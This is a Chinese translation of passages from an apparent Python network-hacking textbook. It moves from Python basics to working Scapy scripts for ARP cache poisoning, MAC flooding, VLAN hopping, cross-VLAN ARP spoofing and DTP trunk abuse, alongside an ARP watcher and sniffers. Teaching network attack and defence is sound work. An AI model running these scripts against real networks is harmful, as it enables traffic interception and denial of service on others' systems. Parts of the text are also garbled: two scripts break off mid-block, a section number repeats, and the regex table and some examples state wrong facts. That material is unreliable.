- 1. **None** 代表完全的空，即值的缺失，也用于指示错误。
- 2. **True** 是真理，且仅仅是真理。
- 3. **False** 定义虚假，但它不是谎言，因为计算机不会说谎。

### 3.4 数据结构

数据可以组织成多种结构，或者——更简单地说——可以保存在不同的容器中。**变量**只能存储一个值，无论它是数字、字符串还是复杂对象。

```
var1 = "hello world"
var2 = 42
```

如果你想按固定顺序保存多个值，通常使用**列表**。

```
buy = ['bread', 'milk', 'cookies']
```

Python 允许你将不同类型的数据存储在一个列表中。

```
list = ['mooh', 3, 'test', 7]
```

**Append** 将数据添加到列表末尾，**del** 删除数据，访问则通过从零开始的索引号控制。

```
print list[2]
del list[2]
list.append('maeh')
```

列表中的元素数量可以用 **len()** 查询。如果你需要一个不可变的列表，则使用**元组**。

```
tupel = ('mooh', 3, 'test', 7)
```

**字典**以无序的方式存储键值对。键可以是任何你喜欢的数据类型，但通常使用字符串。你甚至可以混合不同的数据类型，但作者建议坚持使用一种类型，并优先选择字符串。

```
phonebook = {'donald': 12345,
             'roland': 34223,
             'peter parker': 77742}
```

访问和赋值通过键进行，删除仍然由 **del** 处理。

```
print phonebook['donald']
del phonebook['peter parker']
phonebook['pippi langstrumpf'] = 84109
```

**集合**就像一个只包含键的字典。因此，它通常用于避免重复数据。

```
set = set((1, 2, 3))
```

### 3.5 函数

了解如何存储大量数据固然很好，但如何操作这些数据呢？大多数情况下，答案是：通过函数。我们首先讨论 Python 内置的常用函数，然后介绍如何编写自己的函数。最简单且最常用的函数无疑是 `print`。

```
print "hello sunshine"
```

如果你想打印的不是字符串，首先必须将数据类型转换为字符串。这可以通过 `str()` 函数或使用所谓的**格式字符串**来实现。

```
book = "neuromancer"
times = 2
print "i have read %s only %d times by now" % (book, times)
```

格式字符串定义了应输出的数据类型并即时进行转换。**%s** 代表字符串，**%d** 代表数字（整数），**%f** 代表浮点数。如果需要更多格式，请查阅 Python 官方文档 [doc.python.org](http://doc.python.org)。

另一个常用的函数是 **open**，用于打开文件。

```
file = open("test.txt")
file.writeline("a lot of important information")
file.close()
```

如果将这两个函数结合起来，你可以轻松地将文件内容输出到屏幕上。

```
file = open("test.txt")
print file.read()
file.close()
```

特别是扫描和模糊测试技术通常使用另一个函数 **range**，它通过定义起始值，以及可选的终止值和步长值来生成一个数字列表。

```
range(23, 42)
```

全面概述所有内置函数及其用法远超本书范围，但你可以在浏览器中访问 [doc.python.org](http://doc.python.org) 找到非常好的文档。

最后但同样重要的是，让我们来编写一个自己的**函数**。

```
def greet(name):
    print "Hello " + name

greet('Lucy')
```

关键字 `def` 开始一个新的函数定义，之后你会在圆括号中找到可选的参数。参数可以是命名的，也可以像上面的例子那样是未命名的，并且可以有默认值。

```
def add(a=1, b=1):
    return a + b
```

函数体必须缩进，并紧跟在函数头之后。强制缩进是 Python 的一个特色。其他编程语言使用花括号或 `begin` 和 `end` 等关键字来表示代码块，而 Python 使用缩进来表示。尽管如此，每个程序员都应该练习使用缩进来优化代码的可读性。示例中最后一个未知的关键字 `return` 用于将值返回给调用该函数的代码。如果没有显式的 `return`，函数将返回值 `None`。

```
print add(173, 91)
```

### 3.6 控制结构

到目前为止，我们的程序都是自上而下运行，没有走捷径或做任何决策。是时候改变这一点了！

第一个控制结构 `if` 检查一个表达式的真假。在大多数情况下，它检查一个变量是否具有特定值，或者列表的长度是否大于零。

```
a = "mooh"

if a == "mooh":
    print "Jippie"
```

关于 Python 中的真值简要说明：数据类型 `None` 以及空字符串或空列表都等于 `False`！因此以下示例都不为真。你应该记住这一点，或者把它写在那些装饰着世界上大多数显示器的著名黄色便签纸上。

```
a = []
if a: print "Hooray"

b = None
if b: print "Donald has luck"

c = ""
if c: print "I love rain"
```

如果检查的表达式为假，则可以执行 `else` 块中的代码。

```
list = [range(10)]

if len(list) < 0:
    print ":("
else:
    print ":)"
```

如果你需要对列表测试多个条件，可以使用 **elif** 定义更多条件，但要注意所有条件都按指定的顺序检查，第一个为真的条件将生效。

```
list = [range(10)]

if len(list) < 0:
    print ":("
elif len(list) > 0 and len(list) < 10:
    print ":)"
else:
    print ":D"
```

最后一个示例还展示了如何使用所谓的**布尔运算符**组合条件。你只需用 **and** 和 **or** 将它们链接起来，以定义是两个条件都必须为真，还是只有一个条件为真就能使整个表达式为真。运算符 **not** 用于否定一个条件。此外，应该注意你可以使用圆括号对表达式进行分组，并且可以组合任意多的条件，如下一个示例所示：

```
a = 23
b = 42

if (a < 10 and b > 10) or
    (a > 10 and b < 10) or
    ( (a and not b) and a == 10):
    do_something_very_complicated()
```

我们在这里讨论的最后一个控制结构是**循环**。与其他语言相比，Python 只知道两种循环：**for** 和 **while**。两者都确保某个代码块被反复执行，区别仅在于它们的终止条件。**for** 循环运行直到可迭代数据类型（如列表、元组、集合等）的末尾。

```
books = ('the art of deception',
         'spiderman',
         'firestarter')

for book in books:
    print book
```

for 循环的一个巧妙用法是输出文件内容：

```
for line in open("test.txt"):
    print line
```

相比之下，**while** 循环在其头部定义的条件为真时一直运行。

```
x = 1

while x < 10:
    print "%s" % x
    x = x + 1
```

### 3.7 模块

庞大的 Python 社区为地球上几乎所有问题都编写了模块。你可以免费下载它们（包括源代码）并在自己的程序中使用。在接下来的章节中，我们将广泛使用 Python 的模块系统。你可以借助 **import** 关键字加载模块。

```
import sys
print sys.version
sys.exit(1)
```

如果你想在不添加模块名前缀的情况下使用函数，必须按如下方式导入它们：

```
from sys import exit
exit(1)
```

存在一种特殊方式可以导入模块的所有函数，即使用 *，但作者建议不要使用，因为它可能导致难以调试的名称冲突。

```
from sys import *
exit(1)
```

得益于 Python 的“自带电池”理念，每个 Python 安装都直接包含大量模块，即所谓的标准库。它为各种任务提供了解决方案，例如访问操作系统和文件系统（**sys** 和 **os**）、HTTP 和 Web 访问（**urllib**、**urllib2**、**httplib**、**htmllib** 和 **cookielib**）、FTP（**ftplib**）、Telnet（**telnetlib**）、SMTP（**smtplib**）等等。花时间查阅文档是值得的，无论是在线访问 [doc.python.org](http://doc.python.org)，还是在控制台中输入 `pydoc <module>`。

最后但同样重要的是，让我们来编写一个自己的模块。这就像创建一个目录（例如 mymodule）并在其中放入一个名为 `__init__.py` 的文件一样简单。`__init__.py` 向 Python 表明该目录应被视为一个包，并可以初始化模块的导入（我们这里不涉及）。在该目录中创建另一个名为 `test.py` 的文件，并按照第 3.5 节所述定义 `add()` 函数。就是这样！现在你可以按如下方式使用你的模块：

```
from mymodul.test import add
print add(1, 2)
```

### 3.8 异常

异常，顾名思义，处理的是异常情况，例如硬盘已满、文件不可用或网络连接中断，但也包括错误，如 `SyntaxError`（语言语法使用不当）、`NameError`（你尝试调用一个不存在的属性）或 `ImportError`（导入一个不存在的模块或模块中的函数）。
当异常未被你的程序代码捕获时，它将呈现给坐在屏幕前的可怜家伙。它描述了原因、发生的确切位置以及导致它的调用堆栈。作为程序员，这样的堆栈跟踪对于识别和修复错误非常重要，但你应该避免将其呈现给用户，因此应尝试捕获常见异常，特别是当你能够对它们做出反应时，例如在网络不可达时尝试在短暂停顿后重新连接。要捕获异常，你需要在可能抛出预期异常的代码周围使用 `try/except` 块。异常的名称跟在 `except` 关键字之后，然后是在失败情况下执行的代码。

```
try:
    fh = open("somefile", "r")
except IOError:
    print "Cannot read somefile"
```

### 3.9 正则表达式

借助正则表达式，你能够表达复杂的搜索以及搜索和替换模式。它们可能同时是诅咒和恩赐，因为构造出如此难以阅读的复杂模式很容易，这些模式会引入安全风险或无法被普通人调试，但如果你掌握了它们并保持简单，它们就是一个非常酷的工具。

那么正则表达式在Python中是如何工作的呢？首先你需要导入模块**re**，它提供了**search**和**sub**等函数。顾名思义，search用于搜索，sub用于替换。下面是一个示例：

```
>>> import re
>>> test="<a href='http://www.datenterrorist.de'>Click</a>"
>>> match = re.search(r"href=[\'"](.+)[\'"]", test)
>>> match.group(1)
'http://www.datenterrorist.de'
```

上面的例子展示了正则表达式如何快速变得难以阅读，但让我们逐行分析。导入re模块后，我们声明了变量test，其中包含一个HTML链接字符串。

在下一行中，我们使用正则表达式在变量test中搜索紧跟在关键字href、等号之后，并且位于单引号或双引号之间的内容。

圆括号构成一个分组。search函数返回一个匹配对象，通过group方法和分组索引，`group(1)`或`group(2)`可以返回第一个或第二个分组的内容，但前提是正则表达式匹配成功。你可以为分组命名并使用名称而非索引号。要查看示例，请将浏览器指向[docs.python.org/library/re.html](http://docs.python.org/library/re.html)。

圆括号内的表达式`.+`定义了任意字符（`.`）必须至少出现一次，直至无限次（`+`）。

最重要的表达式及其含义概览可在表3.1中找到。

现在让我们搜索并替换链接为[http://www.springer.com](http://www.springer.com)。

```
>>> re.sub(match.group(1), "http://www.springer.com", test, re.DOTALL | re.MULTILINE)
"<a href='http://www.springer.com'>Click</a>"
```

**表3.1 正则表达式**

| 字符 | 含义 |
| :--- | :--- |
| . | 任意字符 |
| \d | 仅数字 |
| \D | 除数字外的所有字符 |
| \w | 字母字符和特殊符号 |
| \W | 除字母字符和特殊符号外的所有字符 |
| \s | 空格和制表符 |
| [a-z] | 来自列表a-z的一个字符 |
| * | 前置字符或表达式可出现零到一次 |
| + | 前置字符或表达式可出现一次到无限次 |
| ? | 前置字符或表达式必须出现零到一次 |
| 1, 4 | 前置字符或表达式必须出现一到四次 |

瞧，唯一的区别是使用了sub函数以及两个选项`re.DOTALL`和`re.MULTILINE`。通常对于这个简单的例子你不需要它们，但它们非常常用，因此应该在这里提及。`re.DOTALL`确保`.`运算符匹配所有字符包括换行符，而`re.MULTILINE`使得表达式可以跨越多行。

### 3.10 套接字

套接字是操作系统与网络的接口。你在网络中（不仅限于TCP/IP世界）采取的每一个操作，迟早都会通过套接字进入内核空间。如今大多数应用程序程序员使用相当高级的库，这些库向用户隐藏了底层的套接字代码，大多数时候你不需要直接使用套接字编程，但嘿，这是一本网络黑客书，不是吗？因此我们必须玩转内核提供的最低层 :)

为了保持示例尽可能简单，同时编写服务器和客户端代码，让我们编写一个回显服务器，它只是将接收到的每一比特信息发送回去。

```
#!/usr/bin/python

import socket

HOST = 'localhost'
PORT = 1337

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind((HOST, PORT))
s.listen(1)

conn, addr = s.accept()

print 'Connected by', addr

while 1:
    data = conn.recv(1024)
    if not data: break
    conn.send(data)

conn.close()
```

方法`socket.socket(socket.AF_INET, socket.SOCK_STREAM)`创建一个新的TCP套接字，并借助**bind()**方法将其绑定到本地主机的IP和端口1337。**accept()**函数等待直到有人连接，并返回一个与该客户端通信的新套接字及其IP地址。

接下来的while循环使用**recv()**读取1024字节，只要套接字上有数据，就通过**send()**函数将其发送回客户端。如果套接字上没有数据，循环将停止，套接字通过调用**close()**被干净地断开和关闭。

为了测试我们的回显服务器的功能，当然我们还需要一个客户端。你可以懒惰地使用著名的网络瑞士军刀GNU-Netcat（[netcat.sourceforge.net](http://netcat.sourceforge.net)），或者自己快速编写一个。由于这是一本入门书，你应该选择后者。

```
#!/usr/bin/python

import socket

HOST = 'localhost'
PORT = 1337

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))

s.send('Hello, world')
data = s.recv(1024)

s.close()
print 'Received', repr(data)
```

同样，使用**socket()**函数创建了一个新的套接字，但这次我们使用**connect()**方法让它连接到本地主机的1337端口。其余代码应该可以根据前一个示例的解释来理解。

## 第2层攻击

**摘要** 我们通过一个关于第2层攻击的雄心勃勃的章节，开启我们对网络黑客奇妙世界的探索。让我们回顾一下，第2层（参见第2.4节）负责使用MAC地址在以太网中寻址数据包。除了ARP攻击，我们还将研究交换机如何应对DOS攻击，以及如何从VLAN环境中逃脱。

### 4.1 所需模块

在Python中，你不需要关心原始套接字或网络字节序，因此多亏了Philippe Biondi编写的Scapy，Python拥有了世界上最好的数据包生成器，而且易于使用。既不需要像Libnet和C中那样的指针运算，也不会像RawIP和Perl或Scruby和Ruby那样局限于少数几种协议。Scapy可以构建从ARP到IP/ICMP再到TCP/UDP和DNS/DHCP等所有OSI层的数据包，甚至支持更不常见的协议，如BOOTP、GPRS、PPPoE、SNMP、Radius、红外、L2CAP/HCI、EAP。你将在第5.13.1节了解更多关于它的信息。

现在让我们使用Scapy在第2层制造一些麻烦！首先你需要用以下神奇的命令安装它：

```
pip install Scapy
```

然后你就可以开始进行著名的中间人攻击经典之一了！

### 4.2 ARP缓存投毒

ARP（地址解析协议）的功能在第2.6节中已有描述。一台想要向另一台主机发送IP数据包的计算机，必须事先使用ARP协议请求目标主机的MAC地址。这个问题会被广播给网络中的所有成员。在理想的世界中，只有期望的目标计算机会响应。在不那么理想的世界中，攻击者可能每隔几秒就向其受害者发送这样一个ARP响应数据包，但使用自己的MAC地址作为响应，从而将连接重定向到自己。这之所以有效，是因为大多数操作系统会接受它们从未询问过的问题的响应数据包！

```
#!/usr/bin/python

import sys
import time
from scapy.all import sendp, ARP, Ether

if len(sys.argv) < 3:
    print sys.argv[0] + ": <target> <spoof_ip>"
    sys.exit(1)

iface = "eth0"
target_ip = sys.argv[1]
fake_ip = sys.argv[2]

ethernet = Ether()
arp = ARP(pdst=target_ip,
           psrc=fake_ip,
           op="is-at")
packet = ethernet / arp

while True:
    sendp(packet, iface=iface)
    time.sleep(10)
```

借助Scapy，我们构建了一个名为`packet`的数据包，它由一个**Ethernet()**头和一个**ARP()**头组成。在ARP头中，我们设置了受害者的IP地址（`target_ip`）和我们想要劫持所有连接的IP地址（`fake_ip`）。最后一个参数我们定义了**OP-Code** `is-at`，它将数据包声明为ARP响应。之后，`sendp()`函数在一个无限循环中发送数据包，每次发送之间等待10秒。

重要的是要注意，你必须调用`sendp()`函数而不是`send()`函数，因为数据包应该在第2层发送。`send()`函数在第3层发送数据包。

最后要记住的是启用IP转发，否则你的主机会阻止受害者的连接。

```
sysctl net.ipv4.ip_forward=1
```

不要忘记检查你的数据包过滤器（如IPtables、pf或ipfw）的设置，或者直接禁用它。现在，关于枯燥的理论就到这里，让我们跳进一些实用的Python代码吧！

如果你只用`fake_ip`操纵客户端的ARP缓存，你只能得到客户端的数据包，而服务器的响应将保持不可见。图4.1说明了这种情况。

## 4.2 ARP欺骗

为了像图4.2所示那样，通过攻击者的计算机强制建立双向连接，攻击者必须为相关目标伪造客户端和服务器的MAC地址。

我们的第一个代码有点粗糙，发送了大量的ARP数据包。它不仅产生了超出需要的流量，而且非常显眼。隐蔽的攻击者会采用另一种策略。

想要获取IP地址信息的计算机会发送ARP请求。我们将编写一个程序，等待ARP请求，并为每个收到的请求发送一个伪造的ARP响应。在交换网络环境中，这将导致所有连接都流经攻击者的计算机，因为每个ARP缓存中，每个IP地址对应的MAC地址都将是攻击者的MAC地址。这个解决方案比前一个更优雅，也不那么嘈杂，但对于训练有素的管理员来说仍然相当容易被检测到。

伪造的响应数据包会与真实主机的响应并行发送，如图4.3所示。哪个数据包先到达受害者的网卡，哪个就“获胜”。

```python
#!/usr/bin/python

import sys
from scapy.all import sniff, sendp, ARP, Ether

if len(sys.argv) < 2:
    print sys.argv[0] + " <iface>"
    sys.exit(0)

def arp_poison_callback(packet):
    # Got ARP request?
    if packet[ARP].op == 1:
        answer = Ether(dst=packet[ARP].hwsrc) / ARP()
        answer[ARP].op = "is-at"
        answer[ARP].hwdst = packet[ARP].hwsrc
        answer[ARP].psrc = packet[ARP].pdst
        answer[ARP].pdst = packet[ARP].psrc

        print "Fooling " + packet[ARP].psrc + " that " + \
            packet[ARP].pdst + " is me"

        sendp(answer, iface=sys.argv[1])

sniff(prn=arp_poison_callback,
    filter="arp",
    iface=sys.argv[1],
    store=0)
```

函数`sniff()`从参数`iface`指定的接口无限循环读取数据包。接收到的数据包会通过PCAP过滤器`arp`自动过滤，这保证了我们的回调函数`arp_poison_callback`只会被调用并处理ARP数据包。由于参数`store=0`，数据包只会保存在内存中，而不会保存到硬盘上。

函数`arp_poison_callback()`处理我们程序的核心工作。首先，它检查ARP数据包的操作码：当操作码为1时，该数据包是一个ARP请求，我们生成一个响应数据包，该数据包的目标MAC地址和IP地址设置为请求数据包的源MAC地址和IP地址。我们没有定义源MAC地址，因此Scapy会自动插入发送网络接口的地址。

ARP的IP到MAC解析会被缓存一段时间，因为反复请求相同地址的解析是愚蠢的。这个ARP缓存可以通过以下命令显示。

```
arp -an
? (192.168.13.5) at c0:de:de:ad:be:ef [ether] on eth0
```

地址缓存的时间长短取决于操作系统、其版本以及本地配置设置。

为了防御ARP投毒攻击，一方面可以使用静态ARP条目，但根据操作系统的ARP处理代码，这些条目可能会被接收到的ARP响应覆盖；另一方面，可以使用诸如ARP watcher（参见第4.3节）之类的工具。ARP watcher会监视ARP流量并报告可疑行为，但不会阻止它。如今，大多数现代入侵检测系统都能检测到ARP缓存投毒攻击。你应该使用上述脚本来测试你的IDS的功能，看看它的反应。

### 4.3 ARP监视器

接下来，我们编写一个小工具来报告所有新连接到我们网络的设备，因此它必须记住所有IP到MAC的解析。此外，它还可以检测设备是否突然更改了其MAC地址。

```python
#!/usr/bin/python

from scapy.all import sniff, ARP
from signal import signal, SIGINT
import sys

arp_watcher_db_file = "/var/cache/arp-watcher.db"
ip_mac = {}

# Save ARP table on shutdown
def sig_int_handler(signum, frame):
    print "Got SIGINT. Saving ARP database..."
    try:
        f = open(arp_watcher_db_file, "w")
        
        for (ip, mac) in ip_mac.items():
            f.write(ip + " " + mac + "\n")
        
        f.close()
        print "Done."
    except IOError:
        print "Cannot write file " + arp_watcher_db_file
        sys.exit(1)

def watch_arp(pkt):
    # got is-at pkt (ARP response)
    if pkt[ARP].op == 2:
        print pkt[ARP].hwsrc + " " + pkt[ARP].psrc

        # Device is new. Remember it.
        if ip_mac.get(pkt[ARP].psrc) == None:
            print "Found new device " + \
                pkt[ARP].hwsrc + " " + \
                pkt[ARP].psrc
            ip_mac[pkt[ARP].psrc] = pkt[ARP].hwsrc

        # Device is known but has a different IP
        elif ip_mac.get(pkt[ARP].psrc) and \
            ip_mac[pkt[ARP].psrc] != pkt[ARP].hwsrc:
            print pkt[ARP].hwsrc + \
                " has got new ip " + \
                pkt[ARP].psrc + \
                " (old " + ip_mac[pkt[ARP].psrc] + ")"
            ip_mac[pkt[ARP].psrc] = pkt[ARP].hwsrc

signal(SIGINT, sig_int_handler)

if len(sys.argv) < 2:
    print sys.argv[0] + " <iface>"
    sys.exit(0)

try:
    fh = open(arp_watcher_db_file, "r")
except IOError:
    print "Cannot read file " + arp_watcher_db_file
    sys.exit(1)

for line in fh:
    line.chomp()
    (ip, mac) = line.split(" ")
    ip_mac[ip] = mac

sniff(prn=watch_arp,
    filter="arp",
    iface=sys.argv[1],
    store=0)
```

在开始时，我们在`sig_int_handler()`中定义了一个信号处理程序，当用户中断程序时会被调用。此函数会将`ip_mac`字典中所有已知的IP到MAC解析保存到文件中。之后，我们读取该ARP数据库文件，用所有当前已知的解析来初始化程序，如果文件无法读取则退出。然后我们逐行循环读取文件内容，并将每行拆分为IP和MAC，保存到`ip_mac`字典中。现在我们调用已知的函数`sniff()`，它将为每个接收到的ARP数据包调用回调函数`watch_arp`。

函数`watch_arp`实现了程序的核心逻辑。当嗅探到的数据包是`is-at`数据包，即ARP响应时，我们首先检查该IP是否存在于`ip_mac`字典中。如果我们没有找到条目，则该设备是新的，并在屏幕上显示一条消息；否则，我们将MAC地址与我们字典中的MAC地址进行比较。如果不同，该响应很可能是伪造的，我们在屏幕上打印一条消息。在这两种情况下，字典都会用新信息进行更新。

### 4.4 MAC洪泛

交换机与其他计算机一样，其内存大小是有限的，这对于交换机用来记住哪个MAC地址在哪个端口上的MAC地址信息表以及其内部ARP缓存也是如此。有时，当交换机的缓冲区溢出时，它们的反应会有点奇怪。这可能导致从拒绝服务到放弃交换并表现得像一个普通集线器。在集线器模式下，整体流量增加不是唯一的问题，因为所有连接的计算机都可以在没有额外操作的情况下看到完整的流量。你应该测试你的交换机对这些异常情况的反应，这就是下一个脚本的用途。它生成随机的MAC地址并发送到你的交换机，直到缓冲区满。

```python
#!/usr/bin/python

import sys
from scapy.all import *

packet = Ether(src=RandMAC("*:*:*:*:*:*"),
               dst=RandMAC("*:*:*:*:*:*")) / \
        IP(src=RandIP("*.*.*.*"),
           dst=RandIP("*.*.*.*")) / \
        ICMP()

if len(sys.argv) < 2:
    dev = "eth0"
else:
```

### 4.5 VLAN 跳跃

正如第 2.5 节已经提到的，VLAN 并非安全特性，因为现代带标签的 VLAN 所提供的额外安全性，一方面依赖于添加到数据包中的包含 VLAN ID 的头部。这样的数据包可以很容易地用 Scapy 创建。假设我们的计算机连接到 VLAN 1，并希望 ping 通 VLAN 2 上的另一台计算机。

```python
#!/usr/bin/python

from scapy.all import *

packet = Ether(dst="c0:d3:de:ad:be:ef") / \
         Dot1Q(vlan=1) / \
         Dot1Q(vlan=2) / \
         IP(dst="192.168.13.3") / \
         ICMP()

sendp(packet)
```

首先，我们在数据包中设置包含我们 VLAN 标签的头部，然后是目标主机的 VLAN 标签。交换机会移除第一个标签，然后决定如何处理该数据包；当看到第二个 VLAN ID 为 2 的标签时，它决定将其转发到该 VLAN。在某些交换机上，这种攻击只有在通过堆叠连接到其他支持 VLAN 的交换机时才会成功，因为否则它们使用的是基于端口的 VLAN。

### 4.6 让我们玩转交换机

Linux 运行在许多嵌入式网络设备上；因此，借助 Linux，人们可以将自己的计算机变成一个功能齐全的 VLAN 交换机，这并不令人惊讶。你所需要的只是 `vconfig` 工具。根据你的发行版安装所需的软件包后，你可以使用以下命令将你的主机添加到另一个 VLAN。

```
vconfig add eth0 1
```

之后，你必须记得启动新设备并为其分配 VLAN 网络的 IP 地址！

```
ifconfig eth0.1 192.168.13.23 up
```

### 4.7 基于 VLAN 跳跃的 ARP 欺骗

VLAN 将广播流量限制在属于同一 VLAN 的端口内，因此我们默认无法响应所有 ARP 请求，而必须像第一个 ARP 欺骗示例中看到的那样，主动地每隔几秒就告诉受害者我们的 MAC 地址。代码是相同的，唯一的区别在于我们为每个数据包都打上了我们 VLAN 和目标 VLAN 的标签。

```python
#!/usr/bin/python

import time
from scapy.all import sendp, ARP, Ether, Dot1Q

iface = "eth0"
target_ip = '192.168.13.23'
fake_ip = '192.168.13.5'
fake_mac = 'c0:d3:de:ad:be:ef'
our_vlan = 1
target_vlan = 2

packet = Ether() / \
         Dot1Q(vlan=our_vlan) / \
         Dot1Q(vlan=target_vlan) / \
         ARP(hwsrc=fake_mac,
             pdst=target_ip,
             psrc=fake_ip,
             op="is-at")

while True:
    sendp(packet, iface=iface)
    time.sleep(10)
```

幸运的是，防御这类 VLAN 攻击并不那么复杂：如果你真的想隔离你的网络，只需使用物理上分开的交换机！

### 4.8 DTP 滥用

DTP（动态中继协议）是思科发明的一种专有协议，用于让交换机动态协商一个端口是否应该成为中继端口。中继端口通常用于互连交换机和路由器，以共享部分或所有已知的 VLAN。

你需要安装 Scapy 的开发版本才能执行以下代码。要获取源代码，请先安装 Mercurial，然后在控制台中输入以下行来克隆 Scapy 仓库。

```
hg clone http://hg.secdev.org/scapy scapy
```

如果你想跟踪 Scapy 的最新版本，只需不时更新检出即可。

```
cd scapy
hg pull
```

现在你可以用最新最好的版本替换旧版本的 Scapy。

```
pip uninstall Scapy
cd scapy
python setup.py install
```

得益于 DTP 协议及其完全忽视任何安全性的特性，我们现在可以向每个启用了 DTP 的思科设备发送一个 Dynamic-Desirable 数据包，并要求它将我们的端口更改为中继端口。

```python
#!/usr/bin/python

import sys
from scapy.layers.l2 import Dot3, LLC, SNAP
from scapy.contrib.dtp import *

if len(sys.argv) < 2:
    print sys.argv[0] + " <dev>"
    sys.exit()

negotiate_trunk(iface=sys.argv[1])
```

作为可选参数，你可以设置伪造的邻居交换机的 MAC 地址；如果未设置，将自动生成一个随机地址。

攻击可能持续几分钟，但攻击者并不在乎延迟，因为他们知道交换的是连接到每个 VLAN 的可能性！

```
vconfig add eth0 <vlan-id>
ifconfig eth0.<vlan-id> <ip_of_vlan> up
```

没有真正好的理由使用 DTP，所以直接禁用它！

### 4.9 工具

#### 4.9.1 NetCommander

NetCommander 是一个简单的 ARP 欺骗工具。它通过向每个可能的 IP 发送 ARP 请求来搜索网络上的活动计算机。之后，你可以选择要劫持的连接，NetCommander 将自动在这些主机和默认网关之间双向欺骗连接，每隔几秒一次。
该工具的源代码可以从 [github.com/evilsocket/NetCommander](https://github.com/evilsocket/NetCommander) 下载。

#### 4.9.2 Hacker's Hideaway ARP 攻击工具

Hacker's Hideaway ARP 攻击工具比 NetCommander 有更多功能。除了欺骗特定连接外，它还支持对源 IP 的所有 ARP 请求进行被动欺骗以及 MAC 泛洪。
该工具的下载链接是 [packetstormsecurity.org/files/81368/hharp.py.tar.bz2](https://packetstormsecurity.org/files/81368/hharp.py.tar.bz2)。

#### 4.9.3 Loki

Loki 是一个像 Yersinia 一样的第 2 层和第 3 层攻击工具。它可以通过插件扩展，并且有一个漂亮的 GUI。它实现了诸如 ARP 欺骗和泛洪、BGP 和 RIP 路由注入，甚至针对相当不常见的协议（如 HSRP 和 VRRP）的攻击。
Loki 的源代码可以从网站 [www.c0decafe.de/loki.html](http://www.c0decafe.de/loki.html) 获取。

## TCP/IP 技巧

**摘要** 接下来，我们将带您游览 TCP/IP 协议族。这构成了互联网的核心，并使世界上大多数计算机网络得以运转。本章主题名为 TCP/IP，但我们也将在其中涵盖跨越所有层的网络嗅探。

### 5.1 所需模块

得益于 Scapy，创建自己的数据包并让它们踏上旅程非常容易，正如第 4 章已经看到的那样。如果你还没有安装 Scapy，请执行以下行：

```
pip install Scapy
```

### 5.2 一个简单的嗅探器

让我们尝试尽可能简单。互联网以及局域网由大量服务组成。你使用 HTTP(S) 浏览网页，SMTP 发送电子邮件，POP3 或 IMAP 阅读电子邮件，ICQ、IRC、Skype 或 Jabber 聊天等等。

大多数人现在应该已经听说，没有 S 的 HTTP 是不安全的，不应用于通过网络发送银行账户数据。然而，大多数日常使用的协议都是明文协议，如 ICQ 或 SMTP 和 IMAP/POP3。世界上最大的社交网络 Facebook 最近（2011 年中）将 HTTPS 作为默认设置。你可以为大多数常用协议激活 SSL 加密，或者在服务本身不支持 SSL 的情况下在其前面安装 SSL 代理，但只有少数人关心数据安全和加密。

未加密的网络流量是每个攻击者都在寻找的唾手可得的果实。如果攻击者可以轻松读取密码，为什么还要尝试破解它们？如果他们可以劫持当前的管理员会话并通过 IP 欺骗（第 5.6 节）插入自己的命令，为什么还要尝试入侵应用程序服务器？

使用像 Tcpdump (http://www.tcpdump.org) 或 Wireshark (http://www.wireshark.org) 这样的网络嗅探器，管理员可以形象地向用户演示，如果他们不使用加密，别人就可以读取他们的流量。当然，你应该为此演示获得授权，因为管理员绝不应侵犯用户的隐私。未经许可，你只能嗅探你自己的数据包或入侵你网络的入侵者的数据包。

下一个代码片段将演示用 Python 编写自己的嗅探器是多么容易。它使用了来自 [tcpdump.org](http://tcpdump.org) 的著名 PCAP 库。要能够执行源代码，你还必须安装来自 Core Security 的 Python 模块 impacket 和 pcapy。

```
pip install impacket pcapy
```

```python
#!/usr/bin/python

import sys
import getopt
import pcapy
from impacket.ImpactDecoder import EthDecoder


dev = "eth0"
filter = "arp"
decoder = EthDecoder()

# This function will be called for every packet
# and just print it
def handle_packet(hdr, data):
    print decoder.decode(data)


def usage():
    print sys.argv[0] + " -i <dev> -f <pcap_filter>"
    sys.exit(1)

# Parsing parameter
try:
    cmd_opts = "f:i:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-f":
        filter = opt[1]
    elif opt[0] == "-i":
        dev = opt[1]
    else:
```

### 5.3 读写 PCAP 转储文件

接下来，我们将开发一个脚本，它不会以人类可读的格式在屏幕上显示捕获的数据包，而是将它们保存到 PCAP 转储文件中，以便其他网络工具进行进一步处理。如果脚本接收到一个文件作为参数，它将尝试读取该文件，并利用 `EthDecoders` 打印其内容，如第一个示例所示。

```python
#!/usr/bin/python

import sys
import getopt
import pcapy
from impacket.ImpactDecoder import EthDecoder
from impacket.ImpactPacket import IP

dev = "eth0"
decoder = EthDecoder()
input_file = None
dump_file = "sniffer.pcap"


def write_packet(hdr, data):
    print decoder.decode(data)
    dumper.dump(hdr, data)


def read_packet(hdr, data):
    ether = decoder.decode(data)
    if ether.get_ether_type() == IP.ethertype:
        iphdr = ether.child()
        tcphdr = iphdr.child()
        print iphdr.get_ip_src() + ":" + \
                str(tcphdr.get_th_sport()) + \
                " -> " + iphdr.get_ip_dst() + ":" + \
                str(tcphdr.get_th_dport())


def usage():
    print sys.argv[0] + """
    -i <dev>
    -r <input_file>
    -w <output_file>"""
    sys.exit(1)


# Parse parameter
try:
    cmd_opts = "i:r:w:"
    opts, args = getopt.getopt(sys.argv[1:], cmd_opts)
except getopt.GetoptError:
    usage()

for opt in opts:
    if opt[0] == "-w":
        dump_file = opt[1]
    elif opt[0] == "-i":
        dev = opt[1]
    elif opt[0] == "-r":
        input_file = opt[1]
    else:
        usage()

# Start sniffing and write packet to a pcap dump file
if input_file == None:
    pcap = pcapy.open_live(dev, 1500, 0, 100)
    dumper = pcap.dump_open(dump_file)
    pcap.loop(0, write_packet)

# Read a pcap dump file and print it
else:
    pcap = pcapy.open_offline(input_file)
    pcap.loop(0, read_packet)
```

函数 `pcap.dump_open()` 打开一个 PCAP 转储文件用于写入，并返回一个 `Dumper` 对象，该对象提供了一个 `dump()` 方法来写入数据包的头部和载荷。为了读取 PCAP 文件，我们使用 `open_offline()` 方法代替之前使用的 `open_live()` 方法，并将要打开的文件作为唯一参数传递给它。其余的读取过程是类似的。

该示例展示了对数据包数据解码的改进。我们通过使用 ImpactPacket 中 Ethernet 的 `__str__` 方法一次性输出数据包的所有数据。现在我们只解码 IP 和 TCP 头部，并作为示例显示源和目标的 IP 地址及端口。

